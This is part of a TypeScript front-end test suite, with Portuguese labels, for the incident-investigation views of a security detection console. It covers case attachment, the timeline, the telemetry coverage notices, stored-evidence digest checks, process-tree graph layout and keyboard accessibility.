              case_id: 'c1', note_id: 7, schema: 'segark.incident-story/1', nodes: 7, secrets_masked: 2,
              attachment: { id: 'at1', filename: 'historia-a20-20261119T190500Z.json', media_type: 'application/json', size: 4096, sha256: 'ab'.repeat(32) },
            }),
        ],
      ],
      'c1',
    );
    renderApp('/alerts/a20?tab=investigation');
    // beside the graph's controls, never above the chain
    const toolbar = await screen.findByRole('group', { name: 'Como ver a investigação' });
    await user.click(within(toolbar).getByRole('button', { name: /Anexar ao caso/ }));
    const done = await screen.findByText(/Anexada \(2 segredos mascarados\)/);
    expect(done).toHaveAttribute('title', expect.stringContaining('historia-a20-20261119T190500Z.json'));
    expect(screen.getByRole('link', { name: 'abrir o caso' })).toHaveAttribute('href', '/cases/c1');
    const call = mock.to('POST', '/api/alerts/a20/incident-story/snapshot')[0];
    expect(call.body).toEqual({ case_id: 'c1', note: '' });
    expect([call.query.get('window_h'), call.query.get('items')]).toEqual(['6', '20']); // what is on screen is what is kept
  });

  it('without a case the investigation cannot be kept, and says what to do', async () => {
    routes();
    renderApp('/alerts/a20?tab=investigation');
    const attach = await screen.findByRole('button', { name: /Anexar ao caso/ });
    expect(attach).toBeDisabled();
    expect(attach).toHaveAccessibleDescription('Sem caso vinculado');
  });
});

describe('linha do tempo: o modelo', () => {
  it('orders the story in time, the trigger closing its instant, and counts the cut lists', () => {
    const t = buildTimeline(story());
    expect(t.events[0]).toMatchObject({ kind: 'start', owner: G.sshd });
    expect(t.events.map((e) => e.kind).filter((k) => k === 'trigger')).toHaveLength(1);
    const at = t.events.map((e) => e.at);
    expect([...at].sort()).toEqual(at);
    expect(t.events.find((e) => e.kind === 'files' && e.owner === G.sh)).toMatchObject({ weak: true, text: 'gravou /var/www/a.bin' });
    expect(t.events.some((e) => e.owner === G.systemd)).toBe(false); // no start known: no made-up moment
    expect(t.truncated).toBe(1);
  });

  it('offsets read from the detection, both ways', () => {
    const a = '2026-11-19T19:01:00Z';
    expect([offset(a, '2026-11-19T19:00:29Z'), offset(a, '2026-11-19T19:01:44Z'), offset(a, a)]).toEqual(['−31 s', '+44 s', 'no instante']);
    expect([offset(a, '2026-11-19T11:01:00Z'), offset(a, '2026-11-19T19:03:05Z'), offset(null, a)]).toEqual(['−8 h', '+2 min 05 s', '']);
  });
});

describe('cobertura: perdas da janela e identidade do processo', () => {
  const sources = (identified: [number, number, number]) => [
    { source: 'process' as const, rows: 412, identified: 412, first: 'x', last: 'y', retention_days: 90, expired: null },
    { source: 'files' as const, rows: 96, identified: identified[0], first: 'x', last: 'y', retention_days: 90, expired: null },
    { source: 'network' as const, rows: 3, identified: identified[1], first: 'x', last: 'y', retention_days: 90, expired: null },
    { source: 'dns' as const, rows: 4, identified: identified[2], first: 'x', last: 'y', retention_days: 90, expired: null },
    { source: 'detections' as const, rows: 3, identified: 3, first: 'x', last: 'y', retention_days: 365, expired: null },
  ];
  const agent = {
    as_of: '2026-11-20T08:00:00Z', reported_after_window: true, sensor_degraded: false, datafeed_enabled: true, backlog_seconds: 0,
    pending_batches: 0, dropped_rows: 40, queue_losses: { queueLostBatches: 9, queueLostItems: 900 }, sensor_lost_samples: 77, sensor_lost_since_last_status: 0,
  };
  const none = { from: null, to: null };
  const quiet = {
    tracked_since: '2026-11-01T00:00:00Z', covers_window: true, truncated: false,
    collection: { sensor_samples: 0, sensor_events: 0, sensor_alerts: 0, dropped_rows: 0, sensor_restarts: 0, ...none },
    queue: { queue_batches: 0, queue_items: 0, queue_ttl: 0, queue_quota: 0, queue_corrupt: 0, queue_too_large: 0, ...none },
  };
  const open = (coverage: unknown) => {
    installFetch([...sessionRoutes('analyst'), ['GET', '/api/alerts/a20/incident-story', () => json(200, story({ coverage } as Partial<IncidentStory>))]]);
    renderApp('/alerts/a20/story');
    return screen.findByRole('region', { name: 'Cobertura da janela' });
  };

  it('with a history that covers the window, says what was lost IN it and drops the lifetime totals', async () => {
    const block = await open({
      sources: sources([0, 0, 0]),
      agent,
      losses: {
        ...quiet,
        collection: { ...quiet.collection, sensor_samples: 120, dropped_rows: 8, sensor_restarts: 1, from: '2026-11-19T18:50:00Z', to: '2026-11-19T19:10:00Z' },
        queue: { ...quiet.queue, queue_batches: 2, queue_items: 3100, queue_ttl: 2, from: '2026-11-19T15:00:00Z', to: '2026-11-19T19:10:00Z' },
      },
    });
    expect(block).toHaveTextContent('Nesta janela o agente deixou de coletar: 120 amostras perdidas pelo sensor, 8 linhas descartadas antes da fila entre');
    expect(block).toHaveTextContent('O sensor reiniciou 1 vez nesta janela');
    expect(block).toHaveTextContent('A fila do agente descartou 2 lotes (3.100 itens) sem entregar (2 por tempo na fila)');
    expect(block).toHaveTextContent('pode incluir eventos desta janela');
    // the device's totals (9 batches, 77 samples) are about its whole life: with the window's own numbers they are noise
    expect(block).not.toHaveTextContent('desde a criação da fila');
    expect(block).not.toHaveTextContent('contadores atuais do dispositivo');
    expect(block).toHaveTextContent('Arquivos, rede e DNS desta janela não trazem a identidade do processo');
  });

  it('nothing recorded over a covered window is said as such; a history that starts later says where it starts', async () => {
    const clean = await open({ sources: sources([96, 3, 4]), agent: { ...agent, dropped_rows: 0, sensor_lost_samples: 0, queue_losses: {} }, losses: quiet });
    expect(clean).toHaveTextContent('Nenhuma perda registrada pelo agente alcança esta janela (histórico de perdas desde');
    expect(clean).toHaveTextContent('Arquivos, rede e DNS desta janela nomeiam o processo que os fez');
    expect(within(clean).queryByRole('status')).not.toBeInTheDocument();
  });

  it('a history that does not cover the window keeps the lifetime totals, named as such', async () => {
    const block = await open({ sources: sources([2, 1, 0]), agent, losses: { ...quiet, covers_window: false, tracked_since: '2026-11-19T20:00:00Z' } });
    expect(block).toHaveTextContent('O histórico de perdas deste dispositivo começa em');
    expect(block).toHaveTextContent('9 lotes perdidos (900 itens) desde a criação da fila');
    expect(block).toHaveTextContent('Identidade do processo nas linhas da janela: arquivos 2 de 96 · rede 1 de 3 · dns 0 de 4');
  });

  it('identity in words: only the feeds with rows, and nothing for a copy made before the count existed', () => {
    expect(identityText(sources([0, 0, 0]))).toContain('não trazem a identidade do processo');
    expect(identityText(sources([96, 3, 4]))).toContain('nomeiam o processo que os fez');
    expect(identityText(sources([0, 0, 0]).map(({ identified: _, ...rest }) => rest))).toBeNull();
    expect(identityText([{ source: 'files', rows: 0, identified: 0, first: null, last: null, retention_days: 90, expired: null }])).toBeNull();
  });
});

describe('investigação guardada no caso', () => {
  const document = (overrides: Record<string, unknown> = {}) => ({
    schema: 'segark.incident-story/1',
    captured_at: '2026-11-19T19:05:00Z',
    captured_by: 'Ana Analista',
    alert: { id: 'a20', title: 'Download e execução a partir de shell remoto', severity: 'high', status: 'new', policy_id: 'OEDR-BHV-0002', mitre: [], observed_at: '2026-11-19T19:01:00Z', event_id: 'det-1' },
    redaction: { command_line_secrets_masked: 2 },
    story: story({ before_window: true }),
    ...overrides,
  });

  it('opens the stored copy with the same graph and timeline, says it is a copy and asks the telemetry nothing', async () => {
    const mock = installFetch([...sessionRoutes('analyst'), ['GET', '/api/cases/c1/evidence/at1', () => json(200, document())]]);
    renderApp('/cases/c1/evidence/at1');
    expect(await screen.findByText('Investigação guardada como evidência')).toBeInTheDocument();
    const copy = /Cópia feita em .* por Ana Analista\. Mostra o que a plataforma tinha naquele momento e não é atualizada/;
    expect(screen.getAllByRole('status').some((e) => copy.test(e.textContent ?? ''))).toBe(true);
    expect(screen.getByRole('link', { name: 'Download e execução a partir de shell remoto' })).toHaveAttribute('href', '/alerts/a20');
    expect(screen.getByText(/2 credenciais mascaradas na cópia/)).toBeInTheDocument();
    expect(screen.getByRole('group', { name: 'Grafo da detecção' })).toBeInTheDocument();
    expect(screen.getByRole('list', { name: 'Linha do tempo da investigação' })).toBeInTheDocument();
    // a copy cannot be widened or refetched: the notice stays, the button does not
    expect(screen.getByText(/O processo investigado começou antes da janela/)).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: /Ampliar a janela/ })).not.toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Baixar o arquivo' })).toBeInTheDocument();
    expect(mock.calls.filter((c) => c.path.includes('incident-story'))).toHaveLength(0);
  });

  it('a copy opened by a direct link is checked against the digest the case recorded, not the link state', async () => {
    const body = document();
    const digest = createHash('sha256').update(JSON.stringify(body)).digest('hex');
    const open = async (header: Record<string, string>) => {
      installFetch([...sessionRoutes('analyst'), ['GET', '/api/cases/c1/evidence/at1', () => json(200, body, header)]]);
      const view = renderApp('/cases/c1/evidence/at1');
      await screen.findByText('Investigação guardada como evidência');
      return view;
    };
    let view = await open({ 'x-evidence-sha256': digest });
    expect(screen.getByText('Verificada')).toBeInTheDocument();
    expect(screen.getByText(/confere com o SHA-256 registrado no caso/)).toBeInTheDocument();
    view.unmount();
    view = await open({ 'x-evidence-sha256': 'ab'.repeat(32) });
    expect(screen.getByText('Divergente')).toBeInTheDocument();
    expect(screen.getByText(/Não use esta cópia como evidência/)).toBeInTheDocument();
    expect(screen.getByText('ab'.repeat(32))).toBeInTheDocument();
    view.unmount();
    // an older server sends no record, and no state came with the link: said, never "verified"
    await open({});
    expect(screen.getByText('Referência indisponível')).toBeInTheDocument();
    expect(screen.queryByText('Verificada')).not.toBeInTheDocument();
  });

  it('an attachment that is not a stored investigation is not drawn', async () => {
    installFetch([...sessionRoutes('analyst'), ['GET', '/api/cases/c1/evidence/at1', () => json(200, document({ schema: 'other/9' }))]]);
    renderApp('/cases/c1/evidence/at1');
    expect(await screen.findByText(/Pré-visualização indisponível: este anexo não é uma investigação guardada/)).toBeInTheDocument();
    expect(screen.queryByRole('group', { name: 'Grafo da detecção' })).not.toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'voltar ao caso' })).toHaveAttribute('href', '/cases/c1');
  });
});


describe('investigação como superfície principal (lote 2)', () => {
  const detail = () => ({ ...alertFixture(20, { summary: { pid: 700, exe: '/usr/bin/bash', process_guid: G.bash } }), case_id: null, notes: [], history: [], raw: {}, context: null });
  const open = (s: IncidentStory = story()) =>
    installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20', () => json(200, detail())],
      ['GET', '/api/alerts/a20/incident-story', () => json(200, s)],
    ]);
  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it('frames the chain to the detection: whole when it fits, its end (process and trigger) when it does not', () => {
    const g = buildGraph(story(), options());
    const wide = framePath(g, 2000, 600);
    expect(wide.zoom).toBe(1);
    expect(wide.left).toBeLessThanOrEqual(g.byId.get(g.first!)!.x); // the first observed process is in view
    const trigger = g.byId.get(g.trigger!)!;
    const narrow = framePath(g, 700, 500);
    expect(narrow.zoom).toBe(0.8); // never below the readable size
    // the trigger's right edge is inside the viewport, the first ancestors scroll off to the left
    expect((trigger.x + trigger.w) * narrow.zoom - narrow.left).toBeLessThanOrEqual(700);
    expect(narrow.left).toBeGreaterThan(0);
  });

  it('says first how complete the picture is, and folds the notices behind it', async () => {
    const user = userEvent.setup();
    const s = story({ before_window: true, truncated: { ancestors: false, nodes: false, depth: false, items: true } });
    expect(storyIssues(s)).toBe(2);
    open(s);
    renderApp('/alerts/a20?tab=investigation');
    const strip = await screen.findByRole('list', { name: 'Caminho até a detecção' });
    const coverage = within(strip).getByRole('button', { name: /Cobertura\s*2 avisos\s*janela de 12 h/ });
    expect(coverage).toHaveAttribute('aria-expanded', 'false');
    const notices = document.getElementById('sx-notices') as HTMLDetailsElement;
    expect(notices.open).toBe(false);
    expect(notices.querySelector('summary')).toHaveTextContent('Telemetria no período · janela de 12 h · 2 avisos podem deixar o quadro incompleto');
    await user.click(coverage);
    expect(notices.open).toBe(true);
    expect(coverage).toHaveAttribute('aria-expanded', 'true');
    // the graph's own controls stay one line: activity and filters are one click away
    const toolbar = screen.getByRole('group', { name: 'Como ver a investigação' });
    expect(within(toolbar).getByText('Atividade e filtros')).toBeInTheDocument();
  });

  it('a selection the reading does not draw is said, and shown on request', async () => {
    const user = userEvent.setup();
    open();
    renderApp(`/alerts/a20?tab=investigation&node=${encodeURIComponent(processId(G.py))}`);
    const status = await screen.findByText(/está fora do caminho exibido/);
    expect(status).toHaveTextContent('python3 (PID 930) está fora do caminho exibido');
    const graph = screen.getByRole('group', { name: 'Grafo da detecção' });
    expect(within(graph).queryByRole('button', { name: /^Processo python3/ })).not.toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Mostrar no grafo' }));
    expect(within(graph).getByRole('button', { name: /^Processo python3, .*iniciado por sh/ })).toHaveAttribute('aria-pressed', 'true');
    expect(screen.queryByText(/está fora do caminho exibido/)).not.toBeInTheDocument();
    // the inspector kept the same process all along
    expect(within(screen.getByRole('complementary', { name: 'Detalhes do item selecionado' })).getByRole('heading', { name: 'python3' })).toBeInTheDocument();
  });

  it('reveal plans: the branches above a process, and the activity of a group', () => {
    const s = story();
    const deep = revealPlan(s, processId(G.nc), 'path', new Set())!;
    expect([...deep.toggled].sort()).toEqual([toggleKey(G.bash), toggleKey(G.py), toggleKey(G.sh)].sort());
    expect(deep.activity).toBeNull();
    const closed = revealPlan(s, processId(G.nc), 'full', new Set([toggleKey(G.sh)]))!;
    expect(closed.toggled.has(toggleKey(G.sh))).toBe(false); // in the full tree a closed branch is reopened
    expect(revealPlan(s, artifactId(G.curl, 'network'), 'path', new Set())).toMatchObject({ activity: 'all', filter: 'network' });
    expect(revealPlan(s, 'p:nope', 'path', new Set())).toBeNull();
  });

  it('keyboard: the inspector width, the zoom toolbar (one tab stop) and who started a process', async () => {
    const user = userEvent.setup();
    open();
    renderApp('/alerts/a20?tab=investigation');
    const graph = await screen.findByRole('group', { name: 'Grafo da detecção' });
    expect(within(graph).getByRole('button', { name: /^Processo bash, .*iniciado por sshd$/ })).toBeInTheDocument();
    expect(within(graph).getByRole('button', { name: /^Processo systemd, .*primeiro processo observado$/ })).toBeInTheDocument();
    const split = screen.getByRole('separator', { name: 'Largura do painel de detalhes' });
    const before = Number(split.getAttribute('aria-valuenow'));
    split.focus();
    await user.keyboard('{ArrowLeft}{ArrowLeft}');
    expect(Number(split.getAttribute('aria-valuenow'))).toBe(before + 2);
    await user.keyboard('{End}');
    expect(split).toHaveAttribute('aria-valuenow', '18');
    const controls = screen.getByRole('toolbar', { name: 'Controles do grafo' });
    const buttons = within(controls).getAllByRole('button');
    expect(buttons.filter((b) => b.tabIndex === 0)).toHaveLength(1);
    buttons.find((b) => b.tabIndex === 0)!.focus();
    await user.keyboard('{ArrowRight}');
    expect(within(controls).getByRole('button', { name: 'Centralizar na detecção' })).toHaveFocus();
    await user.keyboard('{Home}');
    expect(within(controls).getByRole('button', { name: 'Aproximar' })).toHaveFocus();
    // from the canvas straight to the details
    await user.click(screen.getByRole('button', { name: 'Ir para os detalhes do item selecionado' }));
    expect(document.activeElement).toContainElement(screen.getByRole('complementary', { name: 'Detalhes do item selecionado' }));
    // and the selection is announced
    expect(screen.getByText(/^Selecionado: /)).toHaveTextContent('Selecionado: Download e execução');
  });

  it('on a phone the story opens as the list, with the graph one click away', async () => {
    const user = userEvent.setup();
    vi.stubGlobal('matchMedia', (q: string) => ({ matches: q.includes('max-width: 720px'), addEventListener: () => {}, removeEventListener: () => {} }));
    open();
    renderApp('/alerts/a20?tab=investigation');
    expect(await screen.findByRole('list', { name: 'História do incidente' })).toBeInTheDocument();
    expect(screen.queryByRole('group', { name: 'Grafo da detecção' })).not.toBeInTheDocument();
    await user.click(screen.getByRole('radio', { name: 'Grafo' }));
    expect(await screen.findByRole('group', { name: 'Grafo da detecção' })).toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: /Ampliar/ }));
    expect(screen.getByRole('button', { name: /Fechar tela ampliada/ })).toHaveAttribute('aria-pressed', 'true');
  });
});

describe('árvore completa: irmãos da cadeia e quando ela é o próprio caminho', () => {
  const SCP = `${B}:660:20`;
  /** The chain alone (systemd → sshd → bash, the detection on bash): nothing else in the window. */
  const chainOnly = (o: Partial<IncidentStory> = {}) => story({ nodes: story().nodes.slice(0, 3), ...o });
  /** The chain and one more process sshd started (scp): a sibling of bash under its parent. */
  const withSibling = () => {
    const s = chainOnly({ tree: { has_more_than_path: true, off_path: 1, reason: null } });
    s.nodes.push(
      node({ guid: SCP, parent_guid: G.sshd, relation: 'sibling', level: 0, pid: 660, ppid: 650, path: '/usr/bin/scp', cmdline: 'scp -t /tmp', start: '2026-11-19T12:30:00Z', children_total: 2 }),
    ); // prettier-ignore
    return s;
  };
  const open = (s: IncidentStory) =>
    installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20', () => json(200, { ...alertFixture(20, { summary: { pid: 700, exe: '/usr/bin/bash', process_guid: G.bash } }), case_id: null, notes: [], history: [], raw: {}, context: null })],
      ['GET', '/api/alerts/a20/incident-story', () => json(200, s)],
    ]); // prettier-ignore
  const processes = (g: ReturnType<typeof buildGraph>) => ids(g.nodes.filter((n) => n.kind === 'process'));

  it('model: a sibling waits behind a counter on its ancestor in the path, and is drawn quieter in the full tree', () => {
    const s = withSibling();
    const path = buildGraph(s, options());
    expect(processes(path)).toEqual([processId(G.systemd), processId(G.sshd), processId(G.bash)]);
    expect(path.byId.get(processId(G.sshd))).toMatchObject({ children: 1, childrenShown: false, onPath: true });
    const full = buildGraph(s, options({ mode: 'full' }));
    expect(processes(full)).toContain(processId(SCP));
    expect(full.byId.get(processId(SCP))).toMatchObject({ role: 'sibling', onPath: false, step: null });
    expect(full.byId.get(processId(G.sshd))).toMatchObject({ children: 1, childrenShown: true });
    expect(full.edges.find((e) => e.to === processId(SCP))).toMatchObject({ from: processId(G.sshd), onPath: false });
    // the chain still reads as one straight line beside the sibling
    expect(new Set(full.path.map((id) => centre(full.byId.get(id)!))).size).toBe(1);
    for (const a of full.nodes) for (const b of full.nodes) if (a.id < b.id) expect(overlaps(a, b), `${a.id} × ${b.id}`).toBe(false);
    // the analyst's switch still works both ways
    expect(processes(buildGraph(s, options({ toggled: new Set([toggleKey(G.sshd)]) })))).toContain(processId(SCP));
    expect(processes(buildGraph(s, options({ mode: 'full', toggled: new Set([toggleKey(G.sshd)]) })))).not.toContain(processId(SCP));
    expect(treeExtent(s)).toEqual({ path: 3, offPath: 1, siblings: 1 });
    expect(revealPlan(s, processId(SCP), 'path', new Set())?.toggled).toEqual(new Set([toggleKey(G.sshd)]));
    // the list reads the chain straight down, then the other process sshd started
    expect(storyOrder(s.nodes).map(({ node: n, indent }) => [basename(n.path), indent])).toEqual([
      ['systemd', 0],
      ['sshd', 1],
      ['bash', 2],
      ['scp', 2],
    ]);
  });

  it('model: with only the chain, the full tree is the path again', () => {
    const s = chainOnly();
    expect(treeExtent(s)).toEqual({ path: 3, offPath: 0, siblings: 0 });
    expect(processes(buildGraph(s, options({ mode: 'full' })))).toEqual(processes(buildGraph(s, options())));
    expect(treeReasonText(chainOnly({ tree: { has_more_than_path: false, off_path: 0, reason: 'guid_missing' } }))).toBe('Os processos não trazem identificador (guid)');
    expect(treeReasonText(s)).toBe('Nenhum outro processo na janela da detecção'); // a copy without `tree`
    expect(treeReasonText(chainOnly({ alert: null }))).toBe('Nenhum outro processo na janela investigada');
  });

  it('with nothing off the path the full tree cannot be chosen, says why, and a link asking for it shows the path', async () => {
    const user = userEvent.setup();
    open(chainOnly({ tree: { has_more_than_path: false, off_path: 0, reason: 'process_telemetry_off' } }));
    renderApp('/alerts/a20?tab=investigation&mode=full');
    const full = await screen.findByRole('radio', { name: 'Explorar árvore' });
    expect(full).toHaveAttribute('aria-disabled', 'true');
    expect(full).not.toBeChecked();
    expect(full).toHaveAccessibleDescription('A árvore completa é o próprio caminho: a telemetria de processos está desligada neste host.');
    expect(screen.getByRole('radio', { name: 'Caminho da detecção' })).toBeChecked();
    expect(screen.getByRole('note')).toHaveTextContent('Mostrando o caminho da detecção. A telemetria de processos está desligada neste host.');
    await user.click(full);
    expect(screen.getByRole('radio', { name: 'Caminho da detecção' })).toBeChecked();
    expect(full).not.toBeChecked();
    expect(screen.getByText('3 processos')).toBeInTheDocument();
  });

  it('a sibling under the parent: "+1" on the path, the process itself in the full tree, quieter and described', async () => {
    const user = userEvent.setup();
    open(withSibling());
    renderApp('/alerts/a20?tab=investigation');
    const graph = await screen.findByRole('group', { name: 'Grafo da detecção' });
    const counter = within(graph).getByRole('button', { name: 'Mostrar 1 processo iniciado por sshd' });
    expect(counter).toHaveTextContent('1');
    expect(within(graph).queryByRole('button', { name: /^Processo scp/ })).not.toBeInTheDocument();
    expect(screen.getByText('4 processos (1 fora do caminho) · 3 no grafo')).toBeInTheDocument();
    const full = screen.getByRole('radio', { name: 'Explorar árvore' });
    expect(full).not.toHaveAttribute('aria-disabled');
    expect(screen.queryByRole('note')).not.toBeInTheDocument();
    await user.click(full);
    const scp = within(graph).getByRole('button', { name: /^Processo scp, PID 660, usuário ana, fora do caminho da detecção, iniciado por sshd$/ });
    expect(scp.closest('.sg-process')).toHaveClass('role-sibling');
    expect(screen.getByText('4 processos (1 fora do caminho)')).toBeInTheDocument();
    await user.click(scp);
    const inspector = screen.getByRole('complementary', { name: 'Detalhes do item selecionado' });
    expect(within(inspector).getByText(/fora do caminho, iniciado pelo 1º ancestral/)).toBeInTheDocument();
    expect(inspector).toHaveTextContent('2 (0 nesta história: abra a história a partir dele para vê-los)');
  });
});


describe('the way up to the host root', () => {
  const withChain = (sshd: Partial<StoryNode>, systemd: Partial<StoryNode>, ancestry?: IncidentStory['ancestry']) => {
    const base = story();
    return story({
      ancestry,
      nodes: base.nodes.map((n) => (n.guid === G.sshd ? { ...n, ...sshd } : n.guid === G.systemd ? { ...n, ...systemd } : n)),
    });
  };

  it('draws a step tied only by the parent pid, or inferred, as an association', () => {
    const s = withChain({ link_to_parent: 'ppid' }, { guid: 'inferred:1', source: 'inferred', path: '', link_to_parent: null });
    const sshd = s.nodes.find((n) => n.guid === G.sshd)!;
    const g = buildGraph({ ...s, nodes: s.nodes.map((n) => (n.guid === G.sshd ? { ...n, parent_guid: 'inferred:1' } : n)) }, { mode: 'path', activity: 'none', filters: ALL_FILTERS, toggled: new Set() });
    const up = g.edges.find((e) => e.to === processId(sshd.guid))!;
    expect(up).toMatchObject({ label: 'pai pelo PPID', evidence: 'associated', weak: true, onPath: true });
    const bash = g.edges.find((e) => e.to === processId(G.bash))!;
    expect(bash.evidence).toBe('observed');
  });

  it('names a process without an image by init or its pid, and keeps synthetic keys out of the GUID', () => {
    expect(processLabel({ path: '', pid: 1, source: 'inferred' })).toBe('init');
    expect(processLabel({ path: '', pid: 880, source: 'guid' })).toBe('PID 880');
    expect(processLabel({ path: 'C:\\Windows\\System32\\svchost.exe', pid: 880, source: 'guid' })).toBe('svchost.exe');
    expect(isProcessGuid('win:880:133801632000000000')).toBe(true);
    expect(isProcessGuid(`${B}:1:1`)).toBe(true);
    for (const key of ['inferred:1', 'lineage:1:6000', 'pid:950:abc']) expect(isProcessGuid(key)).toBe(false);
  });

  it('says whether the chain reaches the root and, if not, where it stops', () => {
    expect(ancestryText(story())).toBeNull(); // a copy or an older backend
    expect(ancestryText(story({ ancestry: { complete: true, stop: 'root', missing_pid: null, links: { guid: 2 } } }))).toBe(
      'Cadeia completa: da raiz do host ao processo investigado',
    );
    expect(
      ancestryText(story({ ancestry: { complete: true, stop: 'root', missing_pid: null, links: { guid: 1, ppid: 1, inferred: 1 } } })),
    ).toBe('Cadeia completa: da raiz do host ao processo investigado · 2 ligações associadas pelo PPID (tracejada)');
    expect(ancestryText(story({ ancestry: { complete: false, stop: 'parent_before_telemetry', missing_pid: 880, links: {} } }))).toBe(
      'A cadeia para no pai (PID 880): processo anterior à telemetria do agente, conhecido só pelo identificador',
    );
  });

  it('the inspector selection keeps how a process is tied to its parent', () => {
    const s = withChain({ link_to_parent: 'ppid' }, {}, { complete: true, stop: 'root', missing_pid: null, links: { guid: 1, ppid: 1 } });
    expect(resolveSelection(s, processId(G.sshd))?.node.link_to_parent).toBe('ppid');
  });
});
